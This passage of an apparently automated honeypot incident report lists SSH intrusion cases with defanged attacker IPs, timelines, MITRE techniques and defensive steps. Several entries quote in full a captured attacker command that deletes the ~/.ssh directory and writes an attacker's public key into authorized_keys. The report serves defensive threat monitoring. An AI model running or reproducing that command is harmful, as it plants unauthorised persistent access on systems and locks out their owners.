| `2026-11-29 03:25:55` | `cowrie.command.input` |
| `2026-11-29 03:25:55` | `cowrie.command.failed` |
| `2026-11-29 03:25:55` | `cowrie.command.input` |
| `2026-11-29 03:25:55` | `cowrie.command.failed` |
| `2026-11-29 03:25:55` | `cowrie.command.input` |
| `2026-11-29 03:25:55` | `cowrie.log.closed` |
| `2026-11-29 03:25:55` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.152[.]25` to AbuseIPDB if not already reported
- [ ] Block `35.210.152[.]25` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e6a5fd6ec629

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]78` |
| **First Seen** | 2026-11-29 03:26 |
| **Last Seen** | 2026-11-29 03:26 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:26:31` | `cowrie.session.connect` |
| `2026-11-29 03:26:32` | `cowrie.login.success` |
| `2026-11-29 03:26:32` | `cowrie.session.params` |
| `2026-11-29 03:26:32` | `cowrie.log.closed` |
| `2026-11-29 03:26:32` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]78` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]78` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-91b2e36c0fd5

| Field | Detail |
|---|---|
| **Source IP** | `35.206.140[.]3` |
| **First Seen** | 2026-11-29 03:36 |
| **Last Seen** | 2026-11-29 03:36 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0[.]0 Safari/537.36, Accept-Encoding: gzip, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:36:54` | `cowrie.session.connect` |
| `2026-11-29 03:36:54` | `cowrie.login.success` |
| `2026-11-29 03:36:55` | `cowrie.session.params` |
| `2026-11-29 03:36:55` | `cowrie.command.input` |
| `2026-11-29 03:36:55` | `cowrie.command.input` |
| `2026-11-29 03:36:55` | `cowrie.command.failed` |
| `2026-11-29 03:36:55` | `cowrie.command.input` |
| `2026-11-29 03:36:55` | `cowrie.command.failed` |
| `2026-11-29 03:36:55` | `cowrie.command.input` |
| `2026-11-29 03:36:55` | `cowrie.log.closed` |
| `2026-11-29 03:36:55` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.140[.]3` to AbuseIPDB if not already reported
- [ ] Block `35.206.140[.]3` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-af41c0413dee

| Field | Detail |
|---|---|
| **Source IP** | `103.172.236[.]241` |
| **First Seen** | 2026-11-29 03:38 |
| **Last Seen** | 2026-11-29 03:38 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **Malware Analysis** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 (LOW) |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:38:10` | `cowrie.session.connect` |
| `2026-11-29 03:38:10` | `cowrie.client.version` |
| `2026-11-29 03:38:10` | `cowrie.client.kex` |
| `2026-11-29 03:38:11` | `cowrie.login.success` |
| `2026-11-29 03:38:12` | `cowrie.session.params` |
| `2026-11-29 03:38:12` | `cowrie.command.input` |
| `2026-11-29 03:38:12` | `cowrie.command.failed` |
| `2026-11-29 03:38:13` | `cowrie.log.closed` |
| `2026-11-29 03:38:14` | `cowrie.session.params` |
| `2026-11-29 03:38:14` | `cowrie.command.input` |
| `2026-11-29 03:38:14` | `cowrie.session.file_download` |
| `2026-11-29 03:38:14` | `cowrie.log.closed` |
| `2026-11-29 03:38:20` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.172.236[.]241` to AbuseIPDB if not already reported
- [ ] Block `103.172.236[.]241` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-fbdcdcadbe5b

| Field | Detail |
|---|---|
| **Source IP** | `103.172.236[.]241` |
| **First Seen** | 2026-11-29 03:38 |
| **Last Seen** | 2026-11-29 03:38 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:38:16` | `cowrie.session.connect` |
| `2026-11-29 03:38:16` | `cowrie.client.version` |
| `2026-11-29 03:38:16` | `cowrie.client.kex` |
| `2026-11-29 03:38:17` | `cowrie.login.success` |
| `2026-11-29 03:38:18` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.172.236[.]241` to AbuseIPDB if not already reported
- [ ] Block `103.172.236[.]241` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d3b3cdff9a00

| Field | Detail |
|---|---|
| **Source IP** | `51.75.251[.]135` |
| **First Seen** | 2026-11-29 03:43 |
| **Last Seen** | 2026-11-29 03:43 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **Malware Analysis** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 (LOW) |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:43:54` | `cowrie.session.connect` |
| `2026-11-29 03:43:54` | `cowrie.client.version` |
| `2026-11-29 03:43:54` | `cowrie.client.kex` |
| `2026-11-29 03:43:54` | `cowrie.login.success` |
| `2026-11-29 03:43:55` | `cowrie.session.params` |
| `2026-11-29 03:43:55` | `cowrie.command.input` |
| `2026-11-29 03:43:55` | `cowrie.command.failed` |
| `2026-11-29 03:43:55` | `cowrie.log.closed` |
| `2026-11-29 03:43:56` | `cowrie.session.params` |
| `2026-11-29 03:43:56` | `cowrie.command.input` |
| `2026-11-29 03:43:56` | `cowrie.session.file_download` |
| `2026-11-29 03:43:56` | `cowrie.log.closed` |
| `2026-11-29 03:43:58` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `51.75.251[.]135` to AbuseIPDB if not already reported
- [ ] Block `51.75.251[.]135` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b0b96eb5be4a

| Field | Detail |
|---|---|
| **Source IP** | `51.75.251[.]135` |
| **First Seen** | 2026-11-29 03:43 |
| **Last Seen** | 2026-11-29 03:43 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:43:57` | `cowrie.session.connect` |
| `2026-11-29 03:43:57` | `cowrie.client.version` |
| `2026-11-29 03:43:57` | `cowrie.client.kex` |
| `2026-11-29 03:43:57` | `cowrie.login.success` |
| `2026-11-29 03:43:57` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `51.75.251[.]135` to AbuseIPDB if not already reported
- [ ] Block `51.75.251[.]135` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bf6fda1809dc

| Field | Detail |
|---|---|
| **Source IP** | `74.162.106[.]25` |
| **First Seen** | 2026-11-29 03:51 |
| **Last Seen** | 2026-11-29 03:51 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **Malware Analysis** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 (LOW) |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:51:03` | `cowrie.session.connect` |
| `2026-11-29 03:51:03` | `cowrie.client.version` |
| `2026-11-29 03:51:03` | `cowrie.client.kex` |
| `2026-11-29 03:51:04` | `cowrie.login.success` |
| `2026-11-29 03:51:05` | `cowrie.session.params` |
| `2026-11-29 03:51:05` | `cowrie.command.input` |
| `2026-11-29 03:51:05` | `cowrie.command.failed` |
| `2026-11-29 03:51:05` | `cowrie.log.closed` |
| `2026-11-29 03:51:06` | `cowrie.session.params` |
| `2026-11-29 03:51:06` | `cowrie.command.input` |
| `2026-11-29 03:51:06` | `cowrie.session.file_download` |
| `2026-11-29 03:51:06` | `cowrie.log.closed` |
| `2026-11-29 03:51:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `74.162.106[.]25` to AbuseIPDB if not already reported
- [ ] Block `74.162.106[.]25` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-46c587fb900e

| Field | Detail |
|---|---|
| **Source IP** | `74.162.106[.]25` |
| **First Seen** | 2026-11-29 03:51 |
| **Last Seen** | 2026-11-29 03:51 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:51:08` | `cowrie.session.connect` |
| `2026-11-29 03:51:08` | `cowrie.client.version` |
| `2026-11-29 03:51:08` | `cowrie.client.kex` |
| `2026-11-29 03:51:09` | `cowrie.login.success` |
| `2026-11-29 03:51:09` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `74.162.106[.]25` to AbuseIPDB if not already reported
- [ ] Block `74.162.106[.]25` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-cd12b6314b7c

| Field | Detail |
|---|---|
| **Source IP** | `36.37.73[.]242` |
| **First Seen** | 2026-11-29 03:57 |
| **Last Seen** | 2026-11-29 03:57 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **Malware Analysis** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 (LOW) |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:57:02` | `cowrie.session.connect` |
| `2026-11-29 03:57:02` | `cowrie.client.version` |
| `2026-11-29 03:57:02` | `cowrie.client.kex` |
| `2026-11-29 03:57:03` | `cowrie.login.success` |
| `2026-11-29 03:57:04` | `cowrie.session.params` |
| `2026-11-29 03:57:04` | `cowrie.command.input` |
| `2026-11-29 03:57:04` | `cowrie.command.failed` |
| `2026-11-29 03:57:05` | `cowrie.log.closed` |
| `2026-11-29 03:57:06` | `cowrie.session.params` |
| `2026-11-29 03:57:06` | `cowrie.command.input` |
| `2026-11-29 03:57:06` | `cowrie.session.file_download` |
| `2026-11-29 03:57:06` | `cowrie.log.closed` |
| `2026-11-29 03:57:11` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `36.37.73[.]242` to AbuseIPDB if not already reported
- [ ] Block `36.37.73[.]242` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-80ccf3a24e2f

| Field | Detail |
|---|---|
| **Source IP** | `36.37.73[.]242` |
| **First Seen** | 2026-11-29 03:57 |
| **Last Seen** | 2026-11-29 03:57 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:57:08` | `cowrie.session.connect` |
| `2026-11-29 03:57:08` | `cowrie.client.version` |
| `2026-11-29 03:57:08` | `cowrie.client.kex` |
| `2026-11-29 03:57:09` | `cowrie.login.success` |
| `2026-11-29 03:57:09` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `36.37.73[.]242` to AbuseIPDB if not already reported
- [ ] Block `36.37.73[.]242` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b0782e56625f

| Field | Detail |
|---|---|
| **Source IP** | `35.206.163[.]40` |
| **First Seen** | 2026-11-29 03:58 |
| **Last Seen** | 2026-11-29 03:58 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0[.]0 Safari/537.36, Accept-Encoding: gzip, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 03:58:00` | `cowrie.session.connect` |
| `2026-11-29 03:58:00` | `cowrie.login.success` |
| `2026-11-29 03:58:01` | `cowrie.session.params` |
| `2026-11-29 03:58:01` | `cowrie.command.input` |
| `2026-11-29 03:58:01` | `cowrie.command.input` |
| `2026-11-29 03:58:01` | `cowrie.command.failed` |
| `2026-11-29 03:58:01` | `cowrie.command.input` |
| `2026-11-29 03:58:01` | `cowrie.command.failed` |
| `2026-11-29 03:58:01` | `cowrie.command.input` |
| `2026-11-29 03:58:01` | `cowrie.log.closed` |
| `2026-11-29 03:58:01` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.163[.]40` to AbuseIPDB if not already reported
- [ ] Block `35.206.163[.]40` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (353) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-c5e5140bdadf | HIGH | `12.156.67[.]18` | 2026-11-29 04:01 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-b716345c5674 | HIGH | `12.156.67[.]18` | 2026-11-29 04:01 | Y | 0 | 0 | `T1078 · T1592` |
| IR-47b90fa8dbe8 | HIGH | `138.226.239[.]234` | 2026-11-29 04:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0588c18a20a7 | HIGH | `163.52.135[.]28` | 2026-11-29 04:02 | Y | 1 | 0 | `T1078 · T1592` |
| IR-bed1886e7b4a | HIGH | `77.90.185[.]29` | 2026-11-29 04:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-463e06c43fc6 | HIGH | `177.75.235[.]46` | 2026-11-29 04:02 | Y | 1 | 0 | `T1078 · T1592` |
| IR-04c9222e62a4 | HIGH | `41.204.63[.]118` | 2026-11-29 04:02 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-351aa3e1da35 | HIGH | `41.204.63[.]118` | 2026-11-29 04:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-672c13233be5 | HIGH | `40.71.90[.]11` | 2026-11-29 04:21 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-5341edde5da7 | HIGH | `40.71.90[.]11` | 2026-11-29 04:21 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5ee10c65d332 | HIGH | `78.128.112[.]74` | 2026-11-29 04:22 | Y | 1 | 0 | `T1078 · T1592` |
| IR-14834104c4ea | HIGH | `176.53.159[.]196` | 2026-11-29 04:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c3328f8609eb | HIGH | `144.22.238[.]238` | 2026-11-29 04:27 | Y | 0 | 0 | `T1078 · T1592` |
| IR-22b1bff08b5d | HIGH | `116.123.150[.]231` | 2026-11-29 04:27 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-334e196ca0a4 | HIGH | `116.123.150[.]231` | 2026-11-29 04:28 | Y | 0 | 0 | `T1078 · T1592` |
| IR-24f7edd64d07 | HIGH | `154.51.59[.]118` | 2026-11-29 04:28 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-a1f0218bcf13 | HIGH | `154.51.59[.]118` | 2026-11-29 04:28 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2ef36ce92462 | HIGH | `185.143.197[.]45` | 2026-11-29 04:29 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-e72489533aff | HIGH | `185.143.197[.]45` | 2026-11-29 04:29 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ae1b4094ac22 | HIGH | `185.206.32[.]100` | 2026-11-29 04:31 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-6c0898ea0cf5 | HIGH | `185.206.32[.]100` | 2026-11-29 04:31 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ba13448c7bd2 | HIGH | `40.117.97[.]0` | 2026-11-29 04:46 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-922c0e87ae1b | HIGH | `40.117.97[.]0` | 2026-11-29 04:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6fcdb4a02dac | HIGH | `59.152.168[.]184` | 2026-11-29 04:47 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-d45287ba6edb | HIGH | `59.152.168[.]184` | 2026-11-29 04:47 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4afbfee410bc | HIGH | `112.220.250[.]20` | 2026-11-29 04:50 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-f2192f86be4e | HIGH | `112.220.250[.]20` | 2026-11-29 04:51 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2c0dfdfe8365 | HIGH | `14.103.118[.]74` | 2026-11-29 04:57 | Y | 1 | 0 | `T1021.004 · T1078 · T1592` |
| IR-da2a2cdb4c37 | HIGH | `35.206.153[.]174` | 2026-11-29 05:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3bb448fb35bf | HIGH | `160.119.66[.]206` | 2026-11-29 05:22 | Y | 6 | 0 | `T1059.004 · T1078 · T1105` |
| IR-bd69785be8f5 | HIGH | `114.217.10[.]60` | 2026-11-29 05:36 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-5fe2b9fcb3d6 | HIGH | `50.6.197[.]187` | 2026-11-29 05:43 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-bdce026224da | HIGH | `195.178.110[.]78` | 2026-11-29 05:43 | Y | 0 | 0 | `T1078` |
| IR-fc14db3bdc5a | HIGH | `50.6.197[.]187` | 2026-11-29 05:43 | Y | 0 | 0 | `T1078 · T1592` |
| IR-50f625b79a21 | HIGH | `85.24.223[.]224` | 2026-11-29 05:45 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-0d3cd3ee1340 | HIGH | `85.24.223[.]224` | 2026-11-29 05:45 | Y | 0 | 0 | `T1078 · T1592` |
| IR-28ec1834a338 | HIGH | `163.52.135[.]28` | 2026-11-29 06:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-ccf39a00ab17 | HIGH | `177.75.235[.]46` | 2026-11-29 06:01 | Y | 1 | 0 | `T1078 · T1592` |
| IR-ce7e40b28985 | HIGH | `138.226.239[.]234` | 2026-11-29 06:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-22696ff4c211 | HIGH | `77.90.185[.]29` | 2026-11-29 06:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4a0fc13c809b | HIGH | `50.6.194[.]35` | 2026-11-29 06:26 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-c01bcaf47a67 | HIGH | `50.6.194[.]35` | 2026-11-29 06:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-823f12e96f39 | HIGH | `119.96.173[.]169` | 2026-11-29 06:34 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-8f211e34a24e | HIGH | `119.96.173[.]169` | 2026-11-29 06:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7d82be1f6e04 | HIGH | `176.53.159[.]196` | 2026-11-29 06:51 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d6ed63137cfd | HIGH | `120.27.161[.]48` | 2026-11-29 06:51 | Y | 1 | 0 | `T1078 · T1592` |
| IR-ccabafd5f9e1 | HIGH | `43.156.115[.]178` | 2026-11-29 07:17 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-ee3db85c9ba7 | HIGH | `43.156.115[.]178` | 2026-11-29 07:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7493e221fcd9 | HIGH | `195.178.110[.]78` | 2026-11-29 07:18 | Y | 0 | 0 | `T1078` |
| IR-740e418595b8 | HIGH | `103.48.192[.]48` | 2026-11-29 07:45 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-f3dfdca39ded | HIGH | `103.48.192[.]48` | 2026-11-29 07:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2fdd8feddd08 | HIGH | `206.75.13[.]194` | 2026-11-29 07:49 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-f26d934793ef | HIGH | `206.75.13[.]194` | 2026-11-29 07:50 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b6a798ec2f17 | HIGH | `177.75.235[.]46` | 2026-11-29 08:01 | Y | 1 | 0 | `T1078 · T1592` |
| IR-769c957db64b | HIGH | `138.226.239[.]234` | 2026-11-29 08:06 | Y | 0 | 0 | `T1078 · T1592` |
| IR-02bab8682847 | HIGH | `163.52.135[.]28` | 2026-11-29 08:09 | Y | 1 | 0 | `T1078 · T1592` |
| IR-e61b054716ff | HIGH | `195.178.110[.]78` | 2026-11-29 08:10 | Y | 0 | 0 | `T1078` |
| IR-0dc35f1da044 | HIGH | `179.51.153[.]37` | 2026-11-29 08:19 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-00ef4c04dc4a | HIGH | `179.51.153[.]37` | 2026-11-29 08:19 | Y | 0 | 0 | `T1078 · T1592` |
| IR-680ab35a2068 | HIGH | `107.0.200[.]227` | 2026-11-29 08:19 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-c459a612f9eb | HIGH | `45.162.112[.]34` | 2026-11-29 08:19 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-fa2d9988071e | HIGH | `45.162.112[.]34` | 2026-11-29 08:19 | Y | 0 | 0 | `T1078 · T1592` |
| IR-35c7cfc43eb5 | HIGH | `107.0.200[.]227` | 2026-11-29 08:19 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5743ddf4cff1 | HIGH | `176.53.159[.]196` | 2026-11-29 08:37 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f0d61c6bd604 | HIGH | `138.124.124[.]210` | 2026-11-29 08:37 | Y | 4 | 0 | `T1078` |
| IR-ba01c26f2cd1 | HIGH | `78.128.112[.]74` | 2026-11-29 08:39 | Y | 1 | 0 | `T1078 · T1592` |
| IR-f671c345947b | HIGH | `43.129.56[.]70` | 2026-11-29 08:46 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-0b433fa6e159 | HIGH | `43.129.56[.]70` | 2026-11-29 08:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3209af3f2aa3 | HIGH | `138.124.124[.]212` | 2026-11-29 08:55 | Y | 0 | 0 | `T1078` |
| IR-f1fe1c305957 | HIGH | `138.124.116[.]194` | 2026-11-29 09:03 | Y | 0 | 0 | `T1078` |
| IR-0225e42fa62d | HIGH | `109.160.32[.]162` | 2026-11-29 09:09 | Y | 1 | 0 | `T1078 · T1592` |
| IR-692ffaadea95 | HIGH | `41.33.45[.]100` | 2026-11-29 09:19 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-a8e846a8fb03 | HIGH | `41.33.45[.]100` | 2026-11-29 09:19 | Y | 0 | 0 | `T1078 · T1592` |
| IR-930ea6d9af3a | HIGH | `82.129.237[.]3` | 2026-11-29 09:20 | Y | 0 | 0 | `T1078 · T1592` |
| IR-58317cb41467 | HIGH | `148.103.9[.]8` | 2026-11-29 09:22 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-a225ea321822 | HIGH | `148.103.9[.]8` | 2026-11-29 09:22 | Y | 0 | 0 | `T1078 · T1592` |
| IR-336a66a1af63 | HIGH | `172.104.11[.]34` | 2026-11-29 09:29 | Y | 3 | 0 | `T1078` |
| IR-b57dfd2faa00 | HIGH | `72.253.251[.]7` | 2026-11-29 09:52 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-9b0728ab5e42 | HIGH | `72.253.251[.]7` | 2026-11-29 09:52 | Y | 0 | 0 | `T1078 · T1592` |
| IR-020e1e0fc9c9 | HIGH | `109.160.32[.]162` | 2026-11-29 10:00 | Y | 1 | 0 | `T1078 · T1592` |
